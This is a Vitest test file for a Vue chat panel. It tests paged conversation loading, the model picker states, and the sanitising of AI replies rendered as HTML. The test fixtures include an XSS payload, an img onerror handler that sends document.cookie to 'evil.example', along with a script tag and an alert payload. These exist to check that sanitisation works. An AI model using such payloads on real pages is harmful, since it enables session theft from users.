/**
 * Two things the chat panel owns, in one file because they share a mount.
 *
 * ─── The conversation list walks pages (KOL-185) ─────────────────────────────
 * `loadConversations` was `conversations.value = await listConversations()`,
 * against a route with no cap and no cursor — every chat the account had ever
 * saved, in one response, and a failure swallowed by a bare `catch {}`. It now
 * walks `{ items, nextAfter }` the way `DraftList.vue` does: append, paint after
 * the first page, and a page that fails keeps what arrived and says so.
 *
 * What is pinned below: the request carries a `limit` and the previous page's
 * cursor; the first page is on screen while the second is still in flight; the
 * walk ends with every chat listed; a failed second page keeps the first and
 * puts a sentence under it; and a server from before the cursor — the client and
 * the API deploy independently — still answers a bare array that is read whole.
 *
 * ─── What an AI reply is allowed to put in the page (KOL-176) ────────────────
 *
 * The panel renders an assistant message as HTML — twice over, on two separate
 * `v-html` bindings: the settled message in the transcript, and the buffer as
 * it streams. Both used to be `marked.parse(text)` with nothing between them
 * and the DOM.
 *
 * A model's reply is not trusted input in a multi-tenant product. It is the
 * one place where workspace *content* comes back as *markup*: the tools quote
 * entity titles, summaries and block text into the reply, and in a workspace
 * with invites (KOL-124) that text was written by somebody else. A block
 * holding `<img src=x onerror=…>`, echoed back in an answer, used to execute
 * in the reader's session — no write needed, just a question about the entity.
 *
 * Both paths go through lib/markdown.js now. The allowlist itself is pinned in
 * lib/markdown.test.js; what is pinned here is that *both* bindings use it, and
 * that ordinary markdown in a reply still renders.
 *
 * Falsification: hand either binding `marked.parse(…)` again and the matching
 * case fails on the handler it renders.
 *
 * ─── What the header says when a provider has no models (KOL-125) ───────────
 * A provider whose models are read from its own server — a local Ollama — can
 * be configured and still have nothing to offer: not started yet, or started
 * with nothing pulled. The panel used to hide the model picker whenever the
 * list was empty, which on a keyed provider only ever meant "still loading";
 * now it says which, and the send button refuses a turn there would be no
 * model for. The empty state's advice changed with it, since "add API keys"
 * is advice for the one provider that has no key to add.
 */
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { mount, flushPromises } from '@vue/test-utils';
import ChatPanel from './ChatPanel.vue';
import { getProviders, streamChat } from '../api/chat.js';
import { listConversations, CONVERSATION_PAGE_SIZE } from '../api/conversations.js';

vi.mock('../api/chat.js', () => ({
  getProviders: vi.fn(),
  streamChat: vi.fn(),
}));

vi.mock('../api/conversations.js', () => ({
  listConversations: vi.fn(async () => []),
  createConversation: vi.fn(async () => ({ _id: 'c1', provider: 'anthropic', model: 'a-model', title: '' })),
  getConversation: vi.fn(),
  renameConversation: vi.fn(),
  deleteConversation: vi.fn(),
  generateTitle: vi.fn(async () => ({ title: 'A title' })),
  // The real module's value, so a test can assert the page size is sent without
  // restating it. 200 is `CONVERSATION_LIMIT_MAX` in the route.
  CONVERSATION_PAGE_SIZE: 200,
}));

const HOSTILE = [
  'Here is what the entity says:',
  '',
  '<img src="x" onerror="fetch(\'https://evil.example/\' + document.cookie)">',
  '<script>alert(1)</script>',
  '',
  '**That is all.**',
].join('\n');

beforeEach(() => {
  vi.clearAllMocks();
  localStorage.setItem('INLINE_EDIT_LOG_LEVEL', 'off');
  localStorage.setItem('CHAT_PANEL_LOG_LEVEL', 'off');
  getProviders.mockResolvedValue([
    { id: 'anthropic', name: 'Anthropic', defaultModel: 'a-model', models: ['a-model'] },
  ]);
  // Reset, not just clear: a `…Once` queued by a list test must not survive into
  // the next one, where a stray second page would be read as this panel's.
  listConversations.mockReset();
  listConversations.mockResolvedValue([]);
});

/** A promise this test settles by hand, so a reply can sit half-streamed. */
function deferred() {
  let settle;
  const promise = new Promise((resolve) => { settle = resolve; });
  return { promise, settle };
}

/**
 * Mounts the panel, sends a question, and leaves the reply mid-stream.
 * `release()` finishes it, which is what moves the text onto the settled path.
 */
async function askAndStream(reply, question = 'What does the entity say?') {
  const held = deferred();
  streamChat.mockImplementation(async function* () {
    yield { type: 'delta', content: reply };
    await held.promise;
    yield { type: 'done' };
  });

  const wrapper = mount(ChatPanel, { props: { open: true } });
  await flushPromises();

  await wrapper.get('.chat-input').setValue(question);
  await wrapper.get('.send-btn').trigger('click');
  await flushPromises();

  return {
    wrapper,
    release: async () => {
      held.settle();
      await flushPromises();
    },
  };
}

const assistantHtml = (wrapper) => wrapper.get('.chat-msg.assistant .msg-content').html();

/** Mounts the panel and lets whatever `onMounted` started settle. */
async function mountPanel() {
  const wrapper = mount(ChatPanel, { props: { open: true } });
  await flushPromises();
  return wrapper;
}

/** The titles the sidebar is showing, in the order it shows them. */
const listedTitles = (wrapper) => wrapper.findAll('.convo-title').map(el => el.text());

/** One chat row as `GET /conversations` serves it. */
const chat = (n, at) => ({
  _id: `c${n}`,
  title: `Chat ${n}`,
  autoTitle: true,
  provider: 'anthropic',
  model: 'a-model',
  createdAt: at,
  updatedAt: at,
});

/** The cursor a page hands over: this route's is compound, not a bare id. */
const cursorFor = (row) => ({ updatedAt: row.updatedAt, _id: row._id });

const PAGE_1 = [chat(1, '2026-03-01T10:00:00.000Z'), chat(2, '2026-03-01T09:00:00.000Z')];
const PAGE_2 = [chat(3, '2026-03-01T08:00:00.000Z')];
const CURSOR = cursorFor(PAGE_1[1]);

describe('ChatPanel conversation list', () => {
  it('asks for a page, then asks for the next one with the cursor it was given', async () => {
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockResolvedValueOnce({ items: PAGE_2, nextAfter: null });

    await mountPanel();

    expect(listConversations).toHaveBeenCalledTimes(2);
    expect(listConversations).toHaveBeenNthCalledWith(1, { limit: CONVERSATION_PAGE_SIZE, after: null });
    expect(listConversations).toHaveBeenNthCalledWith(2, { limit: CONVERSATION_PAGE_SIZE, after: CURSOR });
  });

  it('ends a two-page load with every chat listed, in the order they were served', async () => {
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockResolvedValueOnce({ items: PAGE_2, nextAfter: null });

    const wrapper = await mountPanel();

    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2', 'Chat 3']);
    expect(wrapper.find('.sidebar-empty').exists()).toBe(false);
    expect(wrapper.find('.sidebar-error').exists()).toBe(false);
  });

  it('paints the first page while the second is still in flight', async () => {
    const held = deferred();
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockImplementationOnce(() => held.promise);

    const wrapper = await mountPanel();

    // The point of appending rather than assigning at the end: a reader with a
    // long history gets their recent chats immediately.
    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2']);
    expect(wrapper.find('.sidebar-empty').exists()).toBe(false);

    held.settle({ items: PAGE_2, nextAfter: null });
    await flushPromises();
    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2', 'Chat 3']);
  });

  it('keeps the first page when the second one fails, and says the list is short', async () => {
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockRejectedValueOnce(new Error('503 Service Unavailable'));

    const wrapper = await mountPanel();

    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2']);
    expect(wrapper.get('.sidebar-error').text()).toContain('Some of your conversations could not be loaded');
    // The rows that arrived are the only way back into those conversations, so
    // the sentence must not replace them — and must not claim the list is empty.
    expect(wrapper.find('.sidebar-empty').exists()).toBe(false);
  });

  it('a retry after a failed page reloads the walk', async () => {
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockRejectedValueOnce(new Error('503 Service Unavailable'))
      .mockResolvedValueOnce({ items: [...PAGE_1, ...PAGE_2], nextAfter: null });

    const wrapper = await mountPanel();
    expect(wrapper.find('.sidebar-error').exists()).toBe(true);

    await wrapper.get('.sidebar-retry').trigger('click');
    await flushPromises();

    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2', 'Chat 3']);
    expect(wrapper.find('.sidebar-error').exists()).toBe(false);
  });

  it('says so when the very first page fails, with nothing to keep', async () => {
    listConversations.mockRejectedValueOnce(Object.assign(new Error('Unauthorized'), { status: 401 }));

    const wrapper = await mountPanel();

    expect(listedTitles(wrapper)).toEqual([]);
    expect(wrapper.get('.sidebar-error').text()).toContain('Your session has expired');
  });

  it('reads a bare array as the whole answer, for an API from before the cursor', async () => {
    // The client and the API deploy independently (Netlify and Railway), so a
    // browser on this build can be talking to an older server, which answers the
    // unpaged array however it is asked. Then there is nothing to page.
    listConversations.mockResolvedValueOnce([...PAGE_1, ...PAGE_2]);

    const wrapper = await mountPanel();

    expect(listConversations).toHaveBeenCalledTimes(1);
    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2', 'Chat 3']);
  });

  it('still says the list is empty when it really is', async () => {
    listConversations.mockResolvedValueOnce({ items: [], nextAfter: null });

    const wrapper = await mountPanel();

    expect(listedTitles(wrapper)).toEqual([]);
    expect(wrapper.get('.sidebar-empty').text()).toContain('No conversations yet');
    expect(wrapper.find('.sidebar-error').exists()).toBe(false);
  });
});

describe('ChatPanel assistant markdown', () => {
  it('sanitizes the reply while it is still streaming', async () => {
    const { wrapper } = await askAndStream(HOSTILE);

    // The streaming message is the one on screen: the buffer is not pushed
    // into `messages` until the stream is done.
    const html = assistantHtml(wrapper);
    expect(html).not.toContain('onerror');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('evil.example');
    expect(html).toContain('<img');
    expect(wrapper.text()).toContain('Here is what the entity says:');
  });

  it('sanitizes the reply once it has settled into the transcript', async () => {
    const { wrapper, release } = await askAndStream(HOSTILE);
    await release();

    // Streaming is over, so this is the stored message, rendered by the other
    // binding.
    expect(wrapper.find('.cursor').exists()).toBe(false);
    const html = assistantHtml(wrapper);
    expect(html).not.toContain('onerror');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('evil.example');
    expect(html).toContain('<strong>That is all.</strong>');
  });

  it('still renders ordinary markdown in a reply', async () => {
    const { wrapper, release } = await askAndStream([
      '### Three gauges',
      '',
      '1. broad',
      '2. standard',
      '',
      '```js',
      'const gauge = 1676;',
      '```',
      '',
      'See [the entity](/entities/abc).',
    ].join('\n'));
    await release();

    const html = assistantHtml(wrapper);
    expect(html).toContain('<h3>Three gauges</h3>');
    expect(html).toContain('<li>broad</li>');
    expect(html).toContain('class="language-js"');
    expect(html).toContain('href="/entities/abc"');
  });

  it('leaves the question the user typed as text, not markup', async () => {
    const typed = '**bold** <img src=x onerror="alert(1)">';
    const { wrapper } = await askAndStream('Fine.', typed);

    // The user's own message is interpolated, not `v-html`'d — it must stay
    // that way, and a test here is cheaper than noticing later.
    const user = wrapper.get('.chat-msg.user .msg-content');
    expect(user.html()).not.toContain('<strong>');
    expect(user.html()).not.toContain('<img');
    expect(user.text()).toBe(typed);
  });
});

describe('ChatPanel provider and model pickers', () => {
  /** What `GET /chat/providers` serves for a reachable Ollama with nothing pulled. */
  const EMPTY_OLLAMA = { id: 'ollama', name: 'Ollama (local)', models: [], defaultModel: null };

  it('tells a deployment with nothing configured that a base URL is also a way in', async () => {
    getProviders.mockResolvedValue([]);
    const wrapper = await mountPanel();

    const empty = wrapper.get('.chat-empty').text();
    expect(empty).toMatch(/API key/i);
    // The half that was missing: the provider that needs no key at all.
    expect(empty).toMatch(/base\s*URL/i);
    expect(empty).toMatch(/OLLAMA_BASE_URL/);
  });

  it('says a configured provider has no models pulled rather than rendering nothing', async () => {
    getProviders.mockResolvedValue([EMPTY_OLLAMA]);
    const wrapper = await mountPanel();

    // The provider is on the menu — being unreachable or empty is not the
    // same as being unconfigured, and the picker is how its owner sees that.
    expect(wrapper.find('.provider-select').exists()).toBe(true);
    expect(wrapper.find('.model-select').exists()).toBe(false);
    expect(wrapper.get('.model-empty').text()).toBe('no models pulled');
    // And the panel is usable: this is a state to read, not an error page.
    expect(wrapper.find('.chat-empty').exists()).toBe(false);
    expect(wrapper.find('.chat-input').exists()).toBe(true);
  });

  it('refuses to send a turn there is no model for', async () => {
    getProviders.mockResolvedValue([EMPTY_OLLAMA]);
    const wrapper = await mountPanel();

    await wrapper.get('.chat-input').setValue('What is in this wiki?');
    // Typed and still disabled: the turn would be a 503 from the server, so
    // the button says no first.
    expect(wrapper.get('.send-btn').attributes('disabled')).toBeDefined();
    expect(streamChat).not.toHaveBeenCalled();
  });

  it('still shows the model picker for a provider that has models', async () => {
    getProviders.mockResolvedValue([
      { id: 'ollama', name: 'Ollama (local)', models: ['llama3.2:3b', 'qwen2.5:3b'], defaultModel: 'llama3.2:3b' },
    ]);
    const wrapper = await mountPanel();

    const options = wrapper.findAll('.model-select option').map(o => o.text());
    expect(options).toEqual(['llama3.2:3b', 'qwen2.5:3b']);
    expect(wrapper.find('.model-empty').exists()).toBe(false);

    await wrapper.get('.chat-input').setValue('Hello');
    expect(wrapper.get('.send-btn').attributes('disabled')).toBeUndefined();
  });
});
